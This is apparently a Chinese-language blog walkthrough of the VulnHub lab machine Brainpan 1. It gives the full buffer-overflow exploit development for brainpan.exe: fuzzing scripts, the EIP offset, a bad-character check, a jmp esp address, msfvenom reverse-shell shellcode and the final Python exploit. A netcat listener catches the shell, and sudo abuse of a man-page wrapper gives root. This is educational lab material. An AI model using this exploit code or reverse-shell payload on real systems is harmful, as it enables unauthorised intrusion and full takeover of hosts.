---
date: 2023-08-06T21:15:26+08:00
title : 'VulnHub-brainpan1'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.94 scan initiated Sun Aug  6 09:16:52 2023 as: nmap -sT -p- --min-rate 10000 -o reports/nmap-tcp 192.168.56.120
Nmap scan report for 192.168.56.120
Host is up (0.0016s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT      STATE SERVICE
9999/tcp  open  abyss
10000/tcp open  snet-sensor-mgmt
MAC Address: 08:00:27:1C:AE:07 (Oracle VirtualBox virtual NIC)

# Nmap 7.94 scan initiated Sun Aug  6 09:18:23 2023 as: nmap -sU --top-ports 20 -o reports/nmap-udp 192.168.56.120
Nmap scan report for 192.168.56.120
Host is up (0.00068s latency).
PORT      STATE         SERVICE
53/udp    open|filtered domain
67/udp    closed        dhcps
68/udp    open|filtered dhcpc
69/udp    closed        tftp
123/udp   closed        ntp
135/udp   closed        msrpc
137/udp   open|filtered netbios-ns
138/udp   closed        netbios-dgm
139/udp   open|filtered netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   open|filtered microsoft-ds
500/udp   closed        isakmp
514/udp   open|filtered syslog
520/udp   closed        route
631/udp   open|filtered ipp
1434/udp  open|filtered ms-sql-m
1900/udp  closed        upnp
4500/udp  closed        nat-t-ike
49152/udp closed        unknown
MAC Address: 08:00:27:1C:AE:07 (Oracle VirtualBox virtual NIC)

# Nmap 7.94 scan initiated Sun Aug  6 09:18:29 2023 as: nmap -sT -sC -sV -O -A -p9999,10000 -o reports/nmap-details 192.168.56.120
Nmap scan report for 192.168.56.120
Host is up (0.00079s latency).

PORT      STATE SERVICE VERSION
9999/tcp  open  abyss?
| fingerprint-strings:
|   NULL:
|     _| _|
|     _|_|_| _| _|_| _|_|_| _|_|_| _|_|_| _|_|_| _|_|_|
|     _|_| _| _| _| _| _| _| _| _| _| _| _|
|     _|_|_| _| _|_|_| _| _| _| _|_|_| _|_|_| _| _|
|     [________________________ WELCOME TO BRAINPAN _________________________]
|_    ENTER THE PASSWORD
10000/tcp open  http    SimpleHTTPServer 0.6 (Python 2.7.3)
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port9999-TCP:V=7.94%I=7%D=8/6%Time=64CF9DAB%P=x86_64-pc-linux-gnu%r(NUL
SF:L,298,"_\|\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20_\|\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\n_\|_\|_\|\x20\x20\x20\x20_\|\x20\x20_\|_\|\x20\x20\x20\x20_\|_\|_\|\
SF:x20\x20\x20\x20\x20\x20_\|_\|_\|\x20\x20\x20\x20_\|_\|_\|\x20\x20\x20\x
SF:20\x20\x20_\|_\|_\|\x20\x20_\|_\|_\|\x20\x20\n_\|\x20\x20\x20\x20_\|\x2
SF:0\x20_\|_\|\x20\x20\x20\x20\x20\x20_\|\x20\x20\x20\x20_\|\x20\x20_\|\x2
SF:0\x20_\|\x20\x20\x20\x20_\|\x20\x20_\|\x20\x20\x20\x20_\|\x20\x20_\|\x2
SF:0\x20\x20\x20_\|\x20\x20_\|\x20\x20\x20\x20_\|\n_\|\x20\x20\x20\x20_\|\
SF:x20\x20_\|\x20\x20\x20\x20\x20\x20\x20\x20_\|\x20\x20\x20\x20_\|\x20\x2
SF:0_\|\x20\x20_\|\x20\x20\x20\x20_\|\x20\x20_\|\x20\x20\x20\x20_\|\x20\x2
SF:0_\|\x20\x20\x20\x20_\|\x20\x20_\|\x20\x20\x20\x20_\|\n_\|_\|_\|\x20\x2
SF:0\x20\x20_\|\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20_\|_\|_\|\x20\x20_\
SF:|\x20\x20_\|\x20\x20\x20\x20_\|\x20\x20_\|_\|_\|\x20\x20\x20\x20\x20\x2
SF:0_\|_\|_\|\x20\x20_\|\x20\x20\x20\x20_\|\n\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20_\|\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\n\x20\x20\x20\x20\x20\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20_\|\n\n\[________________________\x20WELCOME\x20TO\x20BRAINPAN\x2
SF:0_________________________\]\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20ENTER\x2
SF:0THE\x20PASSWORD\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\n\n\x
SF:20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20>>\x20");
MAC Address: 08:00:27:1C:AE:07 (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 2.6.X|3.X
OS CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3
OS details: Linux 2.6.32 - 3.10
Network Distance: 1 hop

$ gobuster dir -u http://192.168.56.120:10000/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php,zip
/index.html           (Status: 200) [Size: 215]
/bin                  (Status: 301) [Size: 0] [--> /bin/]
```

跟9999端口进行交互：

```text
$ nc 192.168.56.120 9999
_|                            _|
_|_|_|    _|  _|_|    _|_|_|      _|_|_|    _|_|_|      _|_|_|  _|_|_|
_|    _|  _|_|      _|    _|  _|  _|    _|  _|    _|  _|    _|  _|    _|
_|    _|  _|        _|    _|  _|  _|    _|  _|    _|  _|    _|  _|    _|
_|_|_|    _|          _|_|_|  _|  _|    _|  _|_|_|      _|_|_|  _|    _|
                                            _|
                                            _|

[________________________ WELCOME TO BRAINPAN _________________________]
                          ENTER THE PASSWORD

                          >>
```

我们没有密码，所以此时不能交互

```text
$ wget http://192.168.56.120:10000/bin/brainpan.exe
--2023-08-06 09:35:20--  http://192.168.56.120:10000/bin/brainpan.exe
```

正在连接 192.168.56.120:10000... 已连接。

已发出 HTTP 请求，正在等待回应... 200 OK

长度：21190 (21K) [application/x-msdos-program]

正在保存至: “brainpan.exe”

```text
brainpan.exe              100%[=====================================>]  20.69K  --.-KB/s  用时 0s
```

2023-08-06 09:35:20 (112 MB/s) - 已保存 “brainpan.exe” [21190/21190])

```text
$ file documents/brainpan.exe
documents/brainpan.exe: PE32 executable (console) Intel 80386 (stripped to external PDB), for MS Windows, 5 sections
```

确认捆绑信息：

```text
$ binwalk documents/brainpan.exe
DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             Microsoft executable, portable (PE)

$ strings documents/brainpan.exe (只列出了一些有用信息)
!This program cannot be run in DOS mode.
.text
`.data
.rdata
@.bss
.idata
[^_]
AAAA
AAAA
AAAA
AAAA
AAAA
AAAA
AAAA
AAAA
[^_]
[get_reply] s = [%s]
[get_reply] copied %d bytes to buffer
shitstorm
_|                            _|
_|_|_|    _|  _|_|    _|_|_|      _|_|_|    _|_|_|      _|_|_|  _|_|_|
_|    _|  _|_|      _|    _|  _|  _|    _|  _|    _|  _|    _|  _|    _|
_|    _|  _|        _|    _|  _|  _|    _|  _|    _|  _|    _|  _|    _|
_|_|_|    _|          _|_|_|  _|  _|    _|  _|_|_|      _|_|_|  _|    _|
                                            _|
                                            _|
[________________________ WELCOME TO BRAINPAN _________________________]
                          ENTER THE PASSWORD
                          >>
                          ACCESS DENIED
                          ACCESS GRANTED
[+] initializing winsock...
[!] winsock init failed: %d
done.
[!] could not create socket: %d
[+] server socket created.
[!] bind failed: %d
[+] bind done on port %d
[+] waiting for connections.
[+] received connection.
[+] check is %d
[!] accept failed: %d
[+] cleaning up.
-LIBGCCW32-EH-3-SJLJ-GTHR-MINGW32
w32_sharedptr->size == sizeof(W32_EH_SHARED)
../../gcc-3.4.5/gcc/config/i386/w32-shared-ptr.c
GetAtomNameA (atom, s, sizeof(s)) != 0
```

放到windows机上运行一下，记得配置一下防火墙规则

```text
$ nc 192.168.56.1 9999
_|                            _|
_|_|_|    _|  _|_|    _|_|_|      _|_|_|    _|_|_|      _|_|_|  _|_|_|
_|    _|  _|_|      _|    _|  _|  _|    _|  _|    _|  _|    _|  _|    _|
_|    _|  _|        _|    _|  _|  _|    _|  _|    _|  _|    _|  _|    _|
_|_|_|    _|          _|_|_|  _|  _|    _|  _|_|_|      _|_|_|  _|    _|
                                            _|
                                            _|

[________________________ WELCOME TO BRAINPAN _________________________]
                          ENTER THE PASSWORD

                          >> shitstorm
                          ACCESS GRANTED
```

![截图 1](assets/001.png)

```text
$ cat test.py
#!/usr/bin/python
import socket
import time
import sys

size = 100

while True:
    try:
        print "[*] send evil buffer %s bytes" % size
        buffer = 'A' * size

        s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.connect(("192.168.56.1",9999))
        s.send(buffer)
        s.close()

        size += 100
        time.sleep(3)

    except:
        print "[*] Could not connect"
        sys.exit()


$ python2 test.py
[*] send evil buffer 100 bytes
[*] send evil buffer 200 bytes
[*] send evil buffer 300 bytes
[*] send evil buffer 400 bytes
[*] send evil buffer 500 bytes
[*] Could not connect
```

确认在600字节以内有缓冲区溢出

调试后：

![截图 2](assets/002.png)

EAX 累加寄存器

ECX 计数寄存器 还有很多其他约定俗成的用法

ESP 堆栈的指针

```text
EBP base point

$ msf-pattern_create -l 600
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9
```

修改test.py:

```text
#!/usr/bin/python
import socket
import time
import sys

while True:
    try:
        print "[*] send evil buffer bytes"
        buffer = 'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae4Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9'

        s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.connect(("192.168.56.1",9999))
        s.send(buffer)
        s.close()

        time.sleep(3)

    except:
        print "[*] Could not connect"
        sys.exit()
```

调试后：

![截图 3](assets/003.png)

EIP 下一条指令指向的地址

```text
EIP 35724134

$ msf-pattern_offset -q 35724134
[*] Exact match at offset 524
```

偏移524字节

修改test.py

```text
#!/usr/bin/python
import socket
import time
import sys

while True:
    try:
        print "[*] send evil buffer bytes"
        buffer = 'A' * 524 + 'B' * 4 + 'C' * 80
        s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.connect(("192.168.56.1",9999))
        s.send(buffer)
        s.close()

        time.sleep(3)

    except:
        print "[*] Could not connect"
        sys.exit()
```

调试后：

一般的payload在350~400字节

所以我们先进行扩容尝试

修改test.py

```text
#!/usr/bin/python
import socket
import time
import sys

while True:
    try:
        print "[*] send evil buffer bytes"
        buffer = 'A' * 524 + 'B' * 4 + 'C' * 500
        s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.connect(("192.168.56.1",9999))
        s.send(buffer)
        s.close()

        time.sleep(3)

    except:
        print "[*] Could not connect"
        sys.exit()
```

调试后：

```text
005FF910   43434343  CCCC
```

到

```text
005FFAE4   43434343  CCCC

$ python
Python 3.11.4 (main, Jun  7 2023, 10:13:09) [GCC 12.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> 0x005FF910-0x005FFAE4
-468
```

468字节，基本可以做一个payload

检查坏字符 badchar

```text
$ ./badchars -f ruby
badchars = (
  "\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10" +
  "\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20" +
  "\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30" +
  "\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40" +
  "\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50" +
  "\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60" +
  "\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70" +
  "\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80" +
  "\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90" +
  "\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0" +
  "\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0" +
  "\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0" +
  "\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0" +
  "\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0" +
  "\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0" +
  "\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff"
)
```

修改test.py

```text
#!/usr/bin/python
import socket
import time
import sys

while True:
    try:
        print "[*] send evil buffer bytes"

        badchars =(
            "\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10" +
            "\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20" +
            "\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30" +
            "\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40" +
            "\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50" +
            "\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60" +
            "\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70" +
            "\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80" +
            "\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90" +
            "\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0" +
            "\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0" +
            "\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0" +
            "\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0" +
            "\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0" +
            "\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0" +
            "\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff")

        buffer = 'A' * 524 + 'B' * 4 + badchars
        s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.connect(("192.168.56.1",9999))
        s.send(buffer)
        s.close()

        time.sleep(3)

    except:
        print "[*] Could not connect"
        sys.exit()
```

调试后：

选择follow in jump

经过我们筛查，除了已知的00坏字节外，没有别的坏字节

（筛查就是看是否是连续了，00就都是00，如果C1 C3中很突兀的出现了别的字节，那就是坏字节）

```text
$ msf-nasm_shell
nasm > jmp esp
00000000  FFE4              jmp esp
nasm >  msf-nasm_shell
```

immunity debugger可以用python语言执行一些自动化的命令

```text
!mona modules
```

你需要下载mona.py到python27的文件目录下

可以看到这些安全策略都没有启用

```text
Log data, item 8
 Address=0BADF00D
 Message= 0x31170000 | 0x31176000 | 0x00006000 | False  | False   | False |  False   | False  | -1.0- [brainpan.exe] (E:\Users\asus\Desktop\brainpan.exe)

!mona find -s "\xff\xe4" -m brainpan.exe
```

搜索这个程序里那部分操作码是jmp esp

```text
Log data, item 3
 Address=311712F3
 Message=  0x311712f3 : "\xff\xe4" |  {PAGE_EXECUTE_READ} [brainpan.exe] ASLR: False, Rebase: False, SafeSEH: False, OS: False, v-1.0- (E:\Users\asus\Desktop\brainpan.exe)
```

-p 指定模块 -b 指定barchar -e 混淆和排序

```text
$ msfvenom -p linux/x86/shell_reverse_tcp LHOST=192.168.56.121 LPORT=1234 -b '\0x00' -e x86/shikata_ga_nai -f c
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x86 from the payload
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 95 (iteration=0)
x86/shikata_ga_nai chosen with final size 95
Payload size: 95 bytes
Final size of c file: 425 bytes
unsigned char buf[] =
"\xba\x91\x70\x2f\x47\xd9\xe1\xd9\x74\x24\xf4\x58\x33\xc9"
"\xb1\x12\x31\x50\x12\x03\x50\x12\x83\x79\x8c\xcd\xb2\x48"
"\xb6\xe5\xde\xf9\x0b\x59\x4b\xff\x02\xbc\x3b\x99\xd9\xbf"
"\xaf\x3c\x52\x80\x02\x3e\xdb\x86\x65\x56\x1c\xd0\xae\xdf"
"\xf4\x23\xcf\x1b\xd7\xad\x2e\x93\xb1\xfd\xe1\x80\x8e\xfd"
"\x88\xc7\x3c\x81\xd9\x6f\xd1\xad\xae\x07\x45\x9d\x7f\xb5"
"\xfc\x68\x9c\x6b\xac\xe3\x82\x3b\x59\x39\xc4";
```

你也可以在windows机器上试验一下

payload是windows/shell_reverse_tcp

我们指定了shellcode混淆模板，所以在解释的时候会生成桩

所以需要滑过一些字节（其实无论用不用模板都要滑过一些字节，防止解释器抹掉shellcode）

最终test.py:

```text
#!/usr/bin/python
import socket
import time
import sys

while True:
    try:
        print "\n[*] send evil buffer bytes"
        shellcode = (
                    "\xba\x91\x70\x2f\x47\xd9\xe1\xd9\x74\x24\xf4\x58\x33\xc9"
"\xb1\x12\x31\x50\x12\x03\x50\x12\x83\x79\x8c\xcd\xb2\x48"
"\xb6\xe5\xde\xf9\x0b\x59\x4b\xff\x02\xbc\x3b\x99\xd9\xbf"
"\xaf\x3c\x52\x80\x02\x3e\xdb\x86\x65\x56\x1c\xd0\xae\xdf"
"\xf4\x23\xcf\x1b\xd7\xad\x2e\x93\xb1\xfd\xe1\x80\x8e\xfd"
"\x88\xc7\x3c\x81\xd9\x6f\xd1\xad\xae\x07\x45\x9d\x7f\xb5"
"\xfc\x68\x9c\x6b\xac\xe3\x82\x3b\x59\x39\xc4")
        buffer = "A" * 524 + "\xF3\x12\x17\x31" + "\x90" * 20 + shellcode
        s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.connect(("192.168.56.120",9999))
        s.send(buffer)
        s.close()

        time.sleep(3)
    except:
        print "\n[*] Could not connect"
        sys.exit()
```

nc监听，执行python程序

```text
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.56.121] from (UNKNOWN) [192.168.56.120] 48792
id
uid=1002(puck) gid=1002(puck) groups=1002(puck)

puck@brainpan:/home/puck$ ls -liah
total 48K
135777 drwx------ 7 puck puck 4.0K Mar  6  2013 .
131333 drwxr-xr-x 5 root root 4.0K Mar  4  2013 ..
138890 -rw------- 1 puck puck    0 Mar  5  2013 .bash_history
135779 -rw-r--r-- 1 puck puck  220 Mar  4  2013 .bash_logout
135780 -rw-r--r-- 1 puck puck 3.6K Mar  4  2013 .bashrc
135799 drwx------ 3 puck puck 4.0K Mar  4  2013 .cache
138891 drwxrwxr-x 3 puck puck 4.0K Mar  4  2013 .config
135785 -rw------- 1 puck puck   55 Mar  5  2013 .lesshst
138894 drwxrwxr-x 3 puck puck 4.0K Mar  4  2013 .local
135778 -rw-r--r-- 1 puck puck  675 Mar  4  2013 .profile
138220 drwxrwxr-x 4 puck puck 4.0K Aug  7 16:00 .wine
135808 -rwxr-xr-x 1 root root  513 Mar  6  2013 checksrv.sh
135802 drwxrwxr-x 3 puck puck 4.0K Mar  4  2013 web
puck@brainpan:/home/puck$ cat checksrv.sh
#!/bin/bash
# run brainpan.exe if it stops
lsof -i:9999
if [[ $? -eq 1 ]]; then
        pid=`ps aux | grep brainpan.exe | grep -v grep`
        if [[ ! -z $pid ]]; then
                kill -9 $pid
                killall wineserver
                killall winedevice.exe
        fi
        /usr/bin/wine /home/puck/web/bin/brainpan.exe &
fi

# run SimpleHTTPServer if it stops
lsof -i:10000
if [[ $? -eq 1 ]]; then
        pid=`ps aux | grep SimpleHTTPServer | grep -v grep`
        if [[ ! -z $pid ]]; then
                kill -9 $pid
        fi
        cd /home/puck/web
        /usr/bin/python -m SimpleHTTPServer 10000
fi
```

这个可以解释为什么我们在linux机器上可以运行windows的exe文件

```text
puck@brainpan:/home/puck$ sudo -l
Matching Defaults entries for puck on this host:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User puck may run the following commands on this host:
    (root) NOPASSWD: /home/anansi/bin/anansi_util

puck@brainpan:/home/puck$ sudo /home/anansi/bin/anansi_util
Usage: /home/anansi/bin/anansi_util [action]
Where [action] is one of:
  - network
  - proclist
  - manual [command]
```

我们可以看到这个命令可以让我们查看命令信息

```text
puck@brainpan:/home/puck$ sudo /home/anansi/bin/anansi_util manual ip
No manual entry for manual
WARNING: terminal is not fully functional
-  (press RETURN)
IP(8)                                Linux                               IP(8)

NAME
       ip - show / manipulate routing, devices, policy routing and tunnels

SYNOPSIS
       ip [ OPTIONS ] OBJECT { COMMAND | help }

       OBJECT := { link | addr | addrlabel | route | rule | neigh | ntable |
               tunnel | tuntap | maddr | mroute | mrule | monitor | xfrm |
               netns | l2tp }

       OPTIONS := { -V[ersion] | -s[tatistics] | -r[esolve] | -f[amily] { inet
               | inet6 | ipx | dnet | link } | -o[neline] }

OPTIONS
       -V, -Version
              print the version of the ip utility and exit.

       -s, -stats, -statistics
              output more information.  If the option appears twice or more,
              the amount of information increases.  As a rule, the information
              is statistics or some time values.
 Manual page ip(8) line 1 (press h for help or q to quit)
```

可以看到像是一个man界面

我们直接提权就行

输入 !/bin/bash 回车就行

```text
root@brainpan:/usr/share/man# id
uid=0(root) gid=0(root) groups=0(root)

root@brainpan:~# cat b.txt
_|                            _|
_|_|_|    _|  _|_|    _|_|_|      _|_|_|    _|_|_|      _|_|_|  _|_|_|
_|    _|  _|_|      _|    _|  _|  _|    _|  _|    _|  _|    _|  _|    _|
_|    _|  _|        _|    _|  _|  _|    _|  _|    _|  _|    _|  _|    _|
_|_|_|    _|          _|_|_|  _|  _|    _|  _|_|_|      _|_|_|  _|    _|
                                            _|
                                            _|


                                              http://www.techorganic.com
```

总结：缓冲区溢出还是很好玩的

这个靶机玩了两天

就是一个难点

缓冲区溢出

但是只要你熟悉操作

就是不断调试磨时间...
